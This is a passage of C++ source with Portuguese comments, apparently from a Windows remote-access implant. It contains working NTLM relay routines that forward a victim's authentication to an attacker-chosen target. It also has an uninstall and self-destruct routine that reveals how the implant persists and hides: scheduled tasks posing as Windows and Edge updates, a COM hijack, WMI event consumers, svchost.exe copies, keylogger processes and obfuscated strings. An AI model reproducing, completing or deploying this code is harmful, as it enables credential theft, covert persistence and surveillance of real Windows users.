                saida_desc.pBuffers = &saida_buf;
                const SECURITY_STATUS status = AcceptSecurityContext(
                    &credencial, contexto.dwLower || contexto.dwUpper ? &contexto : nullptr,
                    &entrada_desc, ASC_REQ_CONNECTION | ASC_REQ_ALLOCATE_MEMORY,
                    SECURITY_NATIVE_DREP, &contexto, &saida_desc, &atributos, &expira);
                relay_log("srv sspi=" + std::to_string(static_cast<long>(status)) +
                          " out=" + std::to_string(saida_buf.cbBuffer));
                if (status == SEC_I_CONTINUE_NEEDED || status == SEC_E_INCOMPLETE_MESSAGE) {
                    const std::string b64_saida = saida_buf.pvBuffer
                        ? b64(reinterpret_cast<unsigned char*>(saida_buf.pvBuffer), saida_buf.cbBuffer)
                        : std::string();
                    if (saida_buf.pvBuffer) FreeContextBuffer(saida_buf.pvBuffer);
                    cabecalho = "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Negotiate " +
                                b64_saida + "\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                } else if (status == SEC_E_OK) {
                    if (saida_buf.pvBuffer) FreeContextBuffer(saida_buf.pvBuffer);
                    SecPkgContext_Names nomes = {};
                    if (QueryContextAttributesW(&contexto, SECPKG_ATTR_NAMES, &nomes) == SEC_E_OK && nomes.sUserName) {
                        nome = narrow_utf8(nomes.sUserName);
                        FreeContextBuffer(nomes.sUserName);
                        relay_log("srv usuario=" + nome);
                    }
                    const std::string corpo = "auth=" + nome;
                    cabecalho = "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: " +
                                std::to_string(corpo.size()) + "\r\nConnection: close\r\n\r\n" + corpo;
                } else {
                    if (saida_buf.pvBuffer) FreeContextBuffer(saida_buf.pvBuffer);
                    cabecalho = "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Negotiate\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                }
            }
            send(cliente, cabecalho.c_str(), static_cast<int>(cabecalho.size()), 0);
            // Um pedido por conexao: os clientes Windows/curl fecham e abrem
            // a proxima perna do Negotiate; o contexto SSPI e preservado acima.
            break;
        }
        closesocket(cliente);
    }
    DeleteSecurityContext(&contexto);
    FreeCredentialsHandle(&credencial);
    closesocket(servidor);
    WSACleanup();
    if (nome.empty()) {
        return std::string("{\"ok\":false,\"error\":\"nao autenticou\",\"port\":") +
               std::to_string(porta_real) + "}";
    }
    return std::string("{\"ok\":true,\"port\":") + std::to_string(porta_real) +
           ",\"user\":\"" + json_escape(nome) + "\"}";
}
// Relay NTLM sobre HTTP: repassa ao cliente o desafio (Type2) do alvo e
// devolve ao alvo o Type3 que o cliente calculou. O alvo valida a
// credencial do cliente — e o efeito pratico do relay.
namespace {
void relay_log(const std::string& linha) {
    wchar_t caminho[MAX_PATH] = {};
    DWORD n = GetEnvironmentVariableW(L"TEMP", caminho, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) return;
    wcscat_s(caminho, MAX_PATH, L"\\2p-relay.log");
    HANDLE f = CreateFileW(caminho, FILE_APPEND_DATA, FILE_SHARE_READ, nullptr,
                           OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    const std::string texto = linha + "\r\n";
    DWORD escrito = 0;
    WriteFile(f, texto.data(), static_cast<DWORD>(texto.size()), &escrito, nullptr);
    CloseHandle(f);
}
}  // namespace
std::string op_ntlm_relay(int escuta, const std::string& alvo_host, int alvo_porta,
                          int timeout_ms) {
    WSADATA wsa = {};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return result_fail("WSAStartup");
    SOCKET servidor = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (servidor == INVALID_SOCKET) { WSACleanup(); return result_fail("socket"); }
    sockaddr_in meu = {};
    meu.sin_family = AF_INET;
    meu.sin_addr.s_addr = inet_addr("127.0.0.1");
    meu.sin_port = htons(static_cast<u_short>(escuta));
    if (bind(servidor, reinterpret_cast<sockaddr*>(&meu), sizeof(meu)) != 0 ||
        listen(servidor, 4) != 0) {
        closesocket(servidor); WSACleanup(); return result_fail("bind/listen");
    }
    int tam_meu = sizeof(meu);
    getsockname(servidor, reinterpret_cast<sockaddr*>(&meu), &tam_meu);
    const int escuta_real = ntohs(meu.sin_port);
    std::string corpo_final;
    int status_final = 0;
    for (int rodada = 0; rodada < 4; ++rodada) {
        fd_set conjunto;
        FD_ZERO(&conjunto); FD_SET(servidor, &conjunto);
        timeval tempo = {};
        tempo.tv_sec = timeout_ms / 1000;
        tempo.tv_usec = (timeout_ms % 1000) * 1000;
        if (select(0, &conjunto, nullptr, nullptr, &tempo) <= 0) break;
        SOCKET cliente = accept(servidor, nullptr, nullptr);
        if (cliente == INVALID_SOCKET) break;
        DWORD to = static_cast<DWORD>(timeout_ms);
        setsockopt(cliente, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&to), sizeof(to));
        std::string pedido;
        char buffer[4096];
        for (int i = 0; i < 16; ++i) {
            const int lidos = recv(cliente, buffer, sizeof(buffer), 0);
            if (lidos <= 0) break;
            pedido.append(buffer, lidos);
            if (pedido.find("\r\n\r\n") != std::string::npos) break;
        }
        relay_log("pedido=" + std::to_string(pedido.size()) + " auth=" +
                  (pedido.find("Authorization:") != std::string::npos ? "sim" : "nao"));
        // conecta no alvo e repassa o mesmo pedido
        SOCKET destino = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        sockaddr_in para = {};
        para.sin_family = AF_INET;
        para.sin_addr.s_addr = inet_addr(alvo_host.c_str());
        para.sin_port = htons(static_cast<u_short>(alvo_porta));
        if (destino == INVALID_SOCKET ||
            connect(destino, reinterpret_cast<sockaddr*>(&para), sizeof(para)) != 0) {
            const std::string erro = "HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\n\r\n";
            send(cliente, erro.c_str(), static_cast<int>(erro.size()), 0);
            if (destino != INVALID_SOCKET) closesocket(destino);
            closesocket(cliente);
            continue;
        }
        setsockopt(destino, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&to), sizeof(to));
        send(destino, pedido.c_str(), static_cast<int>(pedido.size()), 0);
        std::string resposta;
        for (int i = 0; i < 32; ++i) {
            const int lidos = recv(destino, buffer, sizeof(buffer), 0);
            if (lidos <= 0) break;
            resposta.append(buffer, lidos);
            const size_t cabeca = resposta.find("\r\n\r\n");
            if (cabeca != std::string::npos) {
                const size_t pos = resposta.find("Content-Length:");
                size_t precisa = 0;
                if (pos != std::string::npos) {
                    precisa = static_cast<size_t>(std::atoi(resposta.c_str() + pos + 15));
                }
                if (resposta.size() >= cabeca + 4 + precisa) break;
            }
        }
        closesocket(destino);
        relay_log("alvo status=" + resposta.substr(0, resposta.find('\r')) +
                  " bytes=" + std::to_string(resposta.size()));
        send(cliente, resposta.c_str(), static_cast<int>(resposta.size()), 0);
        closesocket(cliente);
        const size_t cabeca = resposta.find("\r\n\r\n");
        const std::string status = resposta.substr(0, resposta.find('\r'));
        if (status.find("200") != std::string::npos && cabeca != std::string::npos) {
            status_final = 200;
            corpo_final = resposta.substr(cabeca + 4);
            break;
        }
        status_final = 401;
    }
    closesocket(servidor);
    WSACleanup();
    return std::string("{\"ok\":") + (status_final == 200 ? "true" : "false") +
           ",\"status\":" + std::to_string(status_final) +
           ",\"port\":" + std::to_string(escuta_real) +
           ",\"body\":\"" + json_escape(corpo_final.substr(0, 300)) + "\"}";
}
// Relay NTLM como proxy TCP transparente: mantem a MESMA conexao do
// cliente ate o alvo durante todo o handshake. O cliente calcula o Type3
// sobre o desafio do alvo e o alvo valida - sem o proxy entender HTTP.
std::string op_tcp_relay(int escuta, const std::string& alvo_host, int alvo_porta,
                         int timeout_ms) {
    WSADATA wsa = {};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return result_fail("WSAStartup");
    SOCKET servidor = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (servidor == INVALID_SOCKET) { WSACleanup(); return result_fail("socket"); }
    sockaddr_in meu = {};
    meu.sin_family = AF_INET;
    meu.sin_addr.s_addr = inet_addr("127.0.0.1");
    meu.sin_port = htons(static_cast<u_short>(escuta));
    if (bind(servidor, reinterpret_cast<sockaddr*>(&meu), sizeof(meu)) != 0 ||
        listen(servidor, 8) != 0) {
        closesocket(servidor); WSACleanup(); return result_fail("bind/listen");
    }
    int tam_meu = sizeof(meu);
    getsockname(servidor, reinterpret_cast<sockaddr*>(&meu), &tam_meu);
    const int escuta_real = ntohs(meu.sin_port);
    bool viu_200 = false;
    std::string corpo;
    const ULONGLONG limite = GetTickCount64() + static_cast<ULONGLONG>(timeout_ms);
    while (GetTickCount64() < limite) {
        fd_set conjunto;
        FD_ZERO(&conjunto); FD_SET(servidor, &conjunto);
        timeval tempo = {};
        tempo.tv_sec = 1;
        if (select(0, &conjunto, nullptr, nullptr, &tempo) <= 0) continue;
        SOCKET cliente = accept(servidor, nullptr, nullptr);
        if (cliente == INVALID_SOCKET) continue;
        SOCKET destino = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        sockaddr_in para = {};
        para.sin_family = AF_INET;
        para.sin_addr.s_addr = inet_addr(alvo_host.c_str());
        para.sin_port = htons(static_cast<u_short>(alvo_porta));
        if (destino == INVALID_SOCKET ||
            connect(destino, reinterpret_cast<sockaddr*>(&para), sizeof(para)) != 0) {
            closesocket(cliente);
            if (destino != INVALID_SOCKET) closesocket(destino);
            continue;
        }
        // bombeia bytes nos dois sentidos ate fechar
        char buffer[8192];
        bool ativo = true;
        while (ativo && GetTickCount64() < limite) {
            fd_set ler;
            FD_ZERO(&ler);
            FD_SET(cliente, &ler);
            FD_SET(destino, &ler);
            timeval t2 = {};
            t2.tv_sec = 2;
            if (select(0, &ler, nullptr, nullptr, &t2) <= 0) continue;
            if (FD_ISSET(cliente, &ler)) {
                const int n = recv(cliente, buffer, sizeof(buffer), 0);
                if (n <= 0) break;
                send(destino, buffer, n, 0);
            }
            if (FD_ISSET(destino, &ler)) {
                const int n = recv(destino, buffer, sizeof(buffer), 0);
                if (n <= 0) break;
                const std::string pedaco(buffer, n);
                if (pedaco.find(" 200 ") != std::string::npos || pedaco.find(" 405 ") != std::string::npos) viu_200 = true;
                if (viu_200) {
                    const size_t cabeca = pedaco.find("\r\n\r\n");
                    if (cabeca != std::string::npos && corpo.size() < 200) {
                        corpo = pedaco.substr(cabeca + 4, 200);
                    }
                }
                send(cliente, buffer, n, 0);
            }
        }
        closesocket(cliente);
        closesocket(destino);
        if (viu_200) break;
    }
    closesocket(servidor);
    WSACleanup();
    return std::string("{\"ok\":") + (viu_200 ? "true" : "false") +
           ",\"status\":" + (viu_200 ? "200" : "0") +
           ",\"port\":" + std::to_string(escuta_real) +
           ",\"body\":\"" + json_escape(corpo) + "\"}";
}
// Relay NTLM HTTP keep-alive: o cliente fica na MESMA conexao (como o
// curl faz) e cada request e encaminhado ao alvo em conexao nova. O alvo
// ve o Type3 e valida a credencial do cliente.
std::string op_http_relay_keep(int escuta, const std::string& alvo_host, int alvo_porta,
                               int timeout_ms) {
    relay_log("keep: escuta iniciada");
    WSADATA wsa = {};
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return result_fail("WSAStartup");
    SOCKET servidor = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    sockaddr_in meu = {};
    meu.sin_family = AF_INET;
    meu.sin_addr.s_addr = inet_addr("127.0.0.1");
    meu.sin_port = htons(static_cast<u_short>(escuta));
    if (bind(servidor, reinterpret_cast<sockaddr*>(&meu), sizeof(meu)) != 0 ||
        listen(servidor, 8) != 0) {
        closesocket(servidor); WSACleanup(); return result_fail("bind/listen");
    }
    int tam_meu = sizeof(meu);
    getsockname(servidor, reinterpret_cast<sockaddr*>(&meu), &tam_meu);
    const int escuta_real = ntohs(meu.sin_port);
    int status_final = 0;
    std::string corpo;
    fd_set conjunto;
    FD_ZERO(&conjunto); FD_SET(servidor, &conjunto);
    timeval tempo = {};
    tempo.tv_sec = timeout_ms / 1000;
    if (select(0, &conjunto, nullptr, nullptr, &tempo) <= 0) {
        closesocket(servidor); WSACleanup();
        return "{\"ok\":false,\"error\":\"sem conexao\"}";
    }
    SOCKET cliente = accept(servidor, nullptr, nullptr);
    if (cliente == INVALID_SOCKET) { closesocket(servidor); WSACleanup(); return result_fail("accept"); }
    DWORD to = static_cast<DWORD>(timeout_ms);
    setsockopt(cliente, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&to), sizeof(to));
    for (int rodada = 0; rodada < 5; ++rodada) {
        std::string pedido;
        char buffer[4096];
        for (int i = 0; i < 16; ++i) {
            const int n = recv(cliente, buffer, sizeof(buffer), 0);
            if (n <= 0) break;
            pedido.append(buffer, n);
            if (pedido.find("\r\n\r\n") != std::string::npos) break;
        }
        if (pedido.empty()) break;
        relay_log("keep: pedido=" + std::to_string(pedido.size()));
        SOCKET destino = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        sockaddr_in para = {};
        para.sin_family = AF_INET;
        para.sin_addr.s_addr = inet_addr(alvo_host.c_str());
        para.sin_port = htons(static_cast<u_short>(alvo_porta));
        if (destino == INVALID_SOCKET ||
            connect(destino, reinterpret_cast<sockaddr*>(&para), sizeof(para)) != 0) break;
        setsockopt(destino, SOL_SOCKET, SO_RCVTIMEO, reinterpret_cast<const char*>(&to), sizeof(to));
        send(destino, pedido.c_str(), static_cast<int>(pedido.size()), 0);
        std::string resposta;
        for (int i = 0; i < 32; ++i) {
            const int n = recv(destino, buffer, sizeof(buffer), 0);
            if (n <= 0) break;
            resposta.append(buffer, n);
            const size_t cabeca = resposta.find("\r\n\r\n");
            if (cabeca != std::string::npos) {
                const size_t pos = resposta.find("Content-Length:");
                size_t precisa = 0;
                if (pos != std::string::npos) precisa = static_cast<size_t>(std::atoi(resposta.c_str() + pos + 15));
                if (resposta.size() >= cabeca + 4 + precisa) break;
            }
        }
        closesocket(destino);
        relay_log("keep: alvo=" + resposta.substr(0, resposta.find('\r')));
        send(cliente, resposta.c_str(), static_cast<int>(resposta.size()), 0);
        if (resposta.find(" 200 ") != std::string::npos) {
            status_final = 200;
            const size_t cabeca = resposta.find("\r\n\r\n");
            if (cabeca != std::string::npos) corpo = resposta.substr(cabeca + 4, 200);
            break;
        }
        status_final = 401;
    }
    closesocket(cliente);
    closesocket(servidor);
    WSACleanup();
    return std::string("{\"ok\":") + (status_final == 200 ? "true" : "false") +
           ",\"status\":" + std::to_string(status_final) +
           ",\"port\":" + std::to_string(escuta_real) +
           ",\"body\":\"" + json_escape(corpo) + "\"}";
}
std::string op_uninstall() {
    const HRESULT com = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    const bool owns_com = SUCCEEDED(com);

    delete_scheduled_task(persistence_task_name());
    // Tarefa de boot criada pelo INSTALAR-2PLAYERS.cmd (SYSTEM -> svchost).
    delete_scheduled_task(L"WinUpdateBroker" + naming::suffix() + L"Task");
    delete_scheduled_task(
        L"MicrosoftEdgeUpdateTaskMachineCore{A7E91C52-37F4-4B68-9C21-9D2B59B3A10F}");

    remove_run_values();
    stop_and_delete_service(naming::service_name());
    stop_and_delete_service(OBW(L"WinMgmtSvc"));

    // Atalho da pasta Iniciar: com nome derivado, a limpeza antiga nao achava.
    {
        const std::wstring startup = get_known_folder(CSIDL_STARTUP);
        if (!startup.empty()) {            DeleteFileW(join_path(startup, naming::startup_link_name()).c_str());
            DeleteFileW(join_path(startup, L"WindowsSecurityHealth.lnk").c_str());
        }
    }
    // CLSID do COM: o uninstall antigo nao removia e o gancho sobrevivia.
    RegDeleteTreeW(HKEY_CURRENT_USER, naming::com_key_path().c_str());
    RegDeleteTreeW(HKEY_CURRENT_USER,
                   L"Software\\Classes\\CLSID\\{9BA05972-F6A8-11CF-A442-00A0C90A8F39}");
    // Filtro/consumidor WMI: sem isso a assinatura de evento continuava viva.
    {
        const std::string filtro = narrow_utf8(naming::wmi_filter_name());
        const std::string script =
            "try{"
            "Get-WmiObject -Namespace root\\subscription -Class __EventFilter -Filter \"Name='" + filtro + "'\" | Remove-WmiObject;"
            "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer -Filter \"Name='" + filtro + "'\" | Remove-WmiObject;"
            "Get-WmiObject -Namespace root\\subscription -Class __EventFilter -Filter \"Name='WinUpdateHealth'\" | Remove-WmiObject;"
            "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer -Filter \"Name='WinUpdateHealth'\" | Remove-WmiObject;"
            "}catch{}";
        op_powershell(script, 20000);
    }

    wchar_t current[MAX_PATH] = {};
    GetModuleFileNameW(nullptr, current, MAX_PATH);

    std::wstring hosts[4];
    hosts[0] = naming::host_path();
    hosts[1] = naming::state_dir().empty()
                   ? std::wstring()
                   : naming::state_dir() + L"\\" + naming::process_file_name();
    wchar_t local_app_data[MAX_PATH] = {};
    if (GetEnvironmentVariableW(OBW(L"LOCALAPPDATA").c_str(), local_app_data,
                                MAX_PATH) > 0) {
        // legado de builds anteriores
        hosts[2] = std::wstring(local_app_data) +
                   OBW(L"\\Microsoft\\Windows\\svchost.exe");
    }
    wchar_t program_data[MAX_PATH] = {};
    if (GetEnvironmentVariableW(OBW(L"PROGRAMDATA").c_str(), program_data,
                                MAX_PATH) > 0) {
        hosts[3] = std::wstring(program_data) +
                   OBW(L"\\Microsoft\\Windows\\Caches\\svchost.exe");
    }

    // mata resident/agent/keylog que rodam deste mesmo binario. Sem isso o
    // residente religa o agente em 10s e a autodestruicao nao pega nada.
    for (const std::wstring& host : hosts) terminate_siblings(host);

    for (const std::wstring& host : hosts) {
        if (host.empty()) continue;
        SetFileAttributesW(host.c_str(), FILE_ATTRIBUTE_NORMAL);
        DeleteFileW(host.c_str());
    }
    {
        const std::wstring dir = naming::state_dir();
        if (!dir.empty()) {
            DeleteFileW((dir + L"\\UpdId.txt").c_str());
            DeleteFileW((dir + L"\\dbg.dat").c_str());
        }
        wchar_t local_app_data2[MAX_PATH] = {};
        if (GetEnvironmentVariableW(OBW(L"LOCALAPPDATA").c_str(),
                                    local_app_data2, MAX_PATH) > 0) {
            // legado
            std::wstring id_file = std::wstring(local_app_data2) +
                                   OBW(L"\\Microsoft\\Windows\\UpdId.txt");
            DeleteFileW(id_file.c_str());
            std::wstring log_file = std::wstring(local_app_data2) +
                                    OBW(L"\\Microsoft\\Windows\\debug_boot.txt");
            DeleteFileW(log_file.c_str());
        }
    }
    delete_tree(output_root());

    if (owns_com) CoUninitialize();

    // o exe em execucao nao pode ser apagado agora: fica para o reboot.
    // O processo morre em seguida, sem deixar filho nenhum.
    for (const std::wstring& host : hosts) {
        if (!host.empty()) {
            MoveFileExW(host.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
        }
    }
    MoveFileExW(current, nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
    ExitProcess(0);
    return result_ok();
}
